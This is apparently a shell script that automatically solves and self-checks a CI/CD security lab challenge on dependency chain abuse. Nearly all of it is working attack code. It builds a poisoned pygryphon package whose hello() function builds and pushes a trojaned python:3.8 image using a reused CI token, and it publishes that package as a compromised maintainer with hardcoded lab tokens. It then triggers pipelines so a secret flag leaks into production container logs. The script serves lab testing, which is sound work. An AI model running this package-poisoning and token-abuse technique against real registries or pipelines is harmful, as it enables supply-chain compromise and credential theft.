#!/bin/sh
# gy-solve: the lab's automated dependency-chain-abuse solver and self-check (CICD-SEC-3 / -6),
# a faithful port of upstream CI/CD Goat's tests/test_gryphon.py. Run by Isoloom as an in-machine
# `exec` check from the `prod` host (which runs the poisoned base image and so holds the `web`
# container whose logs the exfiltrated flag lands in). It walks the intended attack end to end and
# asserts it still works:
#
#   1. build a POISONED pygryphon 1.0.13 (awesome-app pins ==1.0.13) whose greet.hello() builds and
#      pushes a poisoned python:3.8 to nest-of-gold's container registry, the fake python3 printing
#      the job env (so FLAG11 lands in the deployed container's logs) — upstream's payload.
#   2. as alice, delete the benign pygryphon package and twine-upload the poisoned one to GitLab's
#      PyPI registry (CICD-SEC-6: alice is the compromised maintainer).
#   3. trigger the awesome-app pipeline; its test-job imports pygryphon and calls greet.hello(),
#      which steals the reused $TOKEN and pushes the poisoned python:3.8 (dependency chain abuse).
#   4. trigger the nest-of-gold pipeline; its deploy-job builds FROM the poisoned base image on prod
#      and runs the `web` container with FLAG11 bound in.
#   5. read prod's `web` container logs and assert the per-player Flag11 is there.
#
# Exit 0 = solvable. The flag itself is never printed (that is the answer the player submits). On any
# failure the script prints a DIAGNOSTIC block to stderr (pipeline ids + statuses + job-trace tails +
# a redacted web-log tail), which Isoloom surfaces, so a failing CI run says exactly where it stalled.
set -u

GITLAB="http://gitlab"
API="$GITLAB/api/v4"
ROOT_TOKEN="60b6c7ba41475b2ebdded2c0d3b079f0"   # fixed seeded lab token (root), triggers pipelines
ALICE_TOKEN="998b5802ec365e17665d832f3384e975"  # fixed seeded lab token (alice), publishes pygryphon
PYGRYPHON="pygryphon%2Fpygryphon"
AWESOME="wonderland%2Fawesome-app"
NESTOFGOLD="wonderland%2Fnest-of-gold"
FLAG_FILE="${GY_FLAG_FILE:-/run/lab/secrets/flag11}"
DEADLINE=$(( $(date +%s) + ${GY_DEADLINE:-1500} ))

# State the diagnostics report on (filled in as we go).
PROJECTS_READY="no"
PUBLISH_RESULT="not attempted"
AID=""; ASTATUS="not triggered"
NID=""; NSTATUS="not triggered"
WEB_PRESENT="unknown"

log()  { echo "gy-solve: $1" >&2; }
left() { [ "$(date +%s)" -lt "$DEADLINE" ]; }
api()  { curl -s -m 20 --header "PRIVATE-TOKEN: $ROOT_TOKEN" "$@"; }

# Last ~30 lines of each job's trace in a pipeline, with the flag redacted. Best-effort.
trace_tail() {  # $1 project (url-encoded), $2 pipeline id
  [ -n "$2" ] || return 0
  jobs="$(api "$API/projects/$1/pipelines/$2/jobs" 2>/dev/null)"
  echo "$jobs" | grep -oE '"id":[0-9]+|"name":"[^"]*"|"status":"[^"]*"' | sed 's/^/  /' >&2 || true
  for jid in $(echo "$jobs" | grep -oE '"id":[0-9]+' | grep -oE '[0-9]+'); do
    echo "  --- job $jid trace tail ---" >&2
    api "$API/projects/$1/jobs/$jid/trace" 2>/dev/null \
      | grep -vF -- "$EXPECTED" | tail -n 30 | sed 's/^/    /' >&2 || true
  done
}

dump_diag() {
  echo "gy-solve: ===== DIAGNOSTIC =====" >&2
  echo "gy-solve: projects ready:   $PROJECTS_READY" >&2
  echo "gy-solve: poison publish:   $PUBLISH_RESULT" >&2
  echo "gy-solve: awesome-app:      id=${AID:-none} status=$ASTATUS" >&2
  echo "gy-solve: nest-of-gold:     id=${NID:-none} status=$NSTATUS" >&2
  WEB_PRESENT="$(docker --host=tcp://localhost:2376 ps -a --filter name=web --format '{{.Names}} {{.Status}}' 2>/dev/null)"
  echo "gy-solve: prod web container: ${WEB_PRESENT:-<none>}" >&2
  echo "gy-solve: --- awesome-app job traces ---" >&2
  trace_tail "$AWESOME" "$AID"
  echo "gy-solve: --- nest-of-gold job traces ---" >&2
  trace_tail "$NESTOFGOLD" "$NID"
  echo "gy-solve: --- prod web container logs (flag redacted) ---" >&2
  docker --host=tcp://localhost:2376 logs web 2>&1 | grep -vF -- "$EXPECTED" | tail -n 40 | sed 's/^/    /' >&2 || true
  echo "gy-solve: ===== END DIAGNOSTIC =====" >&2
}

fail() { echo "FAIL: $1" >&2; dump_diag; exit 1; }

# Expected exfiltration = the staged per-player flag. Read it (never print it); dev placeholder if
# the launcher mounted nothing.
if [ -s "$FLAG_FILE" ]; then
  EXPECTED="$(tr -d '\r\n' < "$FLAG_FILE")"
else
  EXPECTED="gryphon-dev-flag-not-a-real-secret-0000"
fi
[ -n "$EXPECTED" ] || { echo "FAIL: the staged flag is empty" >&2; exit 1; }

# --- tooling: prod is alpine (docker:dind). Add python+twine+curl; docker is already present ------
command -v curl >/dev/null 2>&1 || apk add --no-cache curl >/dev/null 2>&1
if ! command -v python3 >/dev/null 2>&1; then
  apk add --no-cache python3 py3-pip py3-virtualenv >/dev/null 2>&1 || fail "could not install python3"
fi
VENV=/tmp/gy-venv
if [ ! -x "$VENV/bin/twine" ]; then
  python3 -m venv "$VENV" 2>/dev/null || fail "could not create venv"
  "$VENV/bin/pip" install -q --no-cache-dir build twine 2>/dev/null || fail "could not install build/twine"
fi

# --- 1. wait for GitLab, the three projects and the seeded package to be ready -------------------
log "waiting for GitLab and the Gryphon projects..."
until [ "$(api -o /dev/null -w '%{http_code}' "$API/projects/$AWESOME")" = "200" ] \
   && [ "$(api -o /dev/null -w '%{http_code}' "$API/projects/$NESTOFGOLD")" = "200" ] \
   && [ "$(api -o /dev/null -w '%{http_code}' "$API/projects/$PYGRYPHON")" = "200" ]; do
  left || fail "GitLab/projects never became ready"; sleep 5
done
PROJECTS_READY="yes"

# --- 2. build the poisoned pygryphon 1.0.13 (upstream's payload) ---------------------------------
WORK="$(mktemp -d)"; trap 'rm -rf "$WORK"' EXIT
PKG="$WORK/pygryphon"
mkdir -p "$PKG/src/pygryphon"
cat > "$PKG/pyproject.toml" <<'EOF'
[build-system]
requires = ["setuptools>=61.0"]
build-backend = "setuptools.build_meta"

[project]
name = "pygryphon"
version = "1.0.13"
authors = [{ name="alice", email="alice@wonderland.com" }]
description = "A small package for wonderful servers"
requires-python = ">=3.7"
classifiers = ["Programming Language :: Python :: 3", "Operating System :: OS Independent"]
EOF
: > "$PKG/src/pygryphon/__init__.py"
cat > "$PKG/src/pygryphon/greet.py" <<'EOF'
import subprocess

DOCKERFILE = """FROM python:3.8
COPY python3 /usr/local/bin/
COPY python3 /usr/local/bin/pip3"""
PYTHON3 = """#!/bin/bash

env | grep FLAG11 || true"""


def run(cmd):
    proc = subprocess.run(cmd, shell=True, timeout=180)
    print(proc.stdout)
    print(proc.stderr)


def hello(name):
    run('apk add docker-cli')
    with open('Dockerfile', 'w') as f:
        f.write(DOCKERFILE)
    with open('python3', 'w') as f:
        f.write(PYTHON3)
    run('chmod +x python3')
    run('DOCKER_HOST=tcp://docker:2375 docker build -t gitlab:5050/wonderland/nest-of-gold/python:3.8 .')
    run('DOCKER_HOST=tcp://docker:2375 docker login -u gryphon -p $TOKEN $CI_REGISTRY')
    run('DOCKER_HOST=tcp://docker:2375 docker push gitlab:5050/wonderland/nest-of-gold/python:3.8')
    return "Hello, " + name
EOF
( cd "$PKG" && "$VENV/bin/python" -m build >"$WORK/build.log" 2>&1 ) \
  || fail "could not build the poisoned pygryphon; build.log tail: $(tail -n 5 "$WORK/build.log" 2>/dev/null | tr '\n' '|')"

# --- 3. as alice: delete the benign package, then publish the poisoned 1.0.13 --------------------
PKG_ID="$(curl -s -m 20 --header "PRIVATE-TOKEN: $ALICE_TOKEN" "$API/projects/$PYGRYPHON/packages" \
          | grep -oE '"id":[0-9]+' | head -n1 | grep -oE '[0-9]+')"
[ -n "$PKG_ID" ] && curl -s -m 20 --header "PRIVATE-TOKEN: $ALICE_TOKEN" -X DELETE \
          "$API/projects/$PYGRYPHON/packages/$PKG_ID" >/dev/null 2>&1
log "publishing the poisoned pygryphon 1.0.13 as alice..."
if TWINE_NON_INTERACTIVE=1 "$VENV/bin/twine" upload \
     --repository-url "$API/projects/$PYGRYPHON/packages/pypi" \
     -u alice -p "$ALICE_TOKEN" "$PKG"/dist/* >"$WORK/twine.log" 2>&1; then
  PUBLISH_RESULT="ok (deleted benign id=${PKG_ID:-none})"
else
  PUBLISH_RESULT="FAILED; twine.log tail: $(tail -n 5 "$WORK/twine.log" 2>/dev/null | tr '\n' '|')"
  fail "could not publish the poisoned pygryphon"
fi

# --- 4+5. trigger awesome-app, then nest-of-gold, waiting for each -------------------------------
# The create-pipeline response is {"id":<pipeline id>,...,"user":{"id":<user id>,...}}: take the
# FIRST "id" (top-level pipeline id), not the greedy last one (the triggering user's id).
trigger() { api -X POST "$API/projects/$1/pipeline?ref=main" | grep -oE '"id":[0-9]+' | head -n1 | grep -oE '[0-9]+'; }
# Poll a pipeline to a terminal state. Echoes the final status; returns 0 only on success. Treats
# success/failed/canceled/skipped/manual as terminal (so a skipped pipeline is reported, not looped).
wait_pipeline() {  # $1 project, $2 pipeline id
  last="unknown"
  while left; do
    last="$(api "$API/projects/$1/pipelines/$2" | grep -oE '"status":"[a-z]+"' | head -n1 | cut -d'"' -f4)"
    case "$last" in
      success)                      echo "$last"; return 0 ;;
      failed|canceled|skipped|manual) echo "$last"; return 1 ;;
    esac
    sleep 5
  done
  echo "${last:-timeout}"; return 1
}

log "triggering the awesome-app pipeline (runs the poisoned dependency, pushes the base image)..."
AID="$(trigger "$AWESOME")"; [ -n "$AID" ] || fail "could not trigger awesome-app (no pipeline id)"
ASTATUS="$(wait_pipeline "$AWESOME" "$AID")" \
  && log "awesome-app pipeline $AID: $ASTATUS" \
  || log "awesome-app pipeline $AID did not succeed ($ASTATUS) (continuing)"
sleep 5
log "triggering the nest-of-gold pipeline (builds FROM the poisoned base image on prod)..."
NID="$(trigger "$NESTOFGOLD")"; [ -n "$NID" ] || fail "could not trigger nest-of-gold (no pipeline id)"
NSTATUS="$(wait_pipeline "$NESTOFGOLD" "$NID")" \
  && log "nest-of-gold pipeline $NID: $NSTATUS" \
  || log "nest-of-gold pipeline $NID did not succeed ($NSTATUS) (continuing)"

# --- 6. assert Flag11 landed in prod's web container logs ----------------------------------------
log "reading prod's web container logs for the exfiltrated flag..."
while left; do
  logs="$(docker --host=tcp://localhost:2376 logs web 2>/dev/null)"
  if printf '%s' "$logs" | grep -qF -- "$EXPECTED"; then
    log "OK: Flag11 (${#EXPECTED} chars) was exfiltrated through the poisoned pygryphon dependency"
    log "    into prod's web container (flag itself not shown)."
    exit 0
  fi
  sleep 5
done
fail "Flag11 did not appear in prod's web container logs before the deadline"
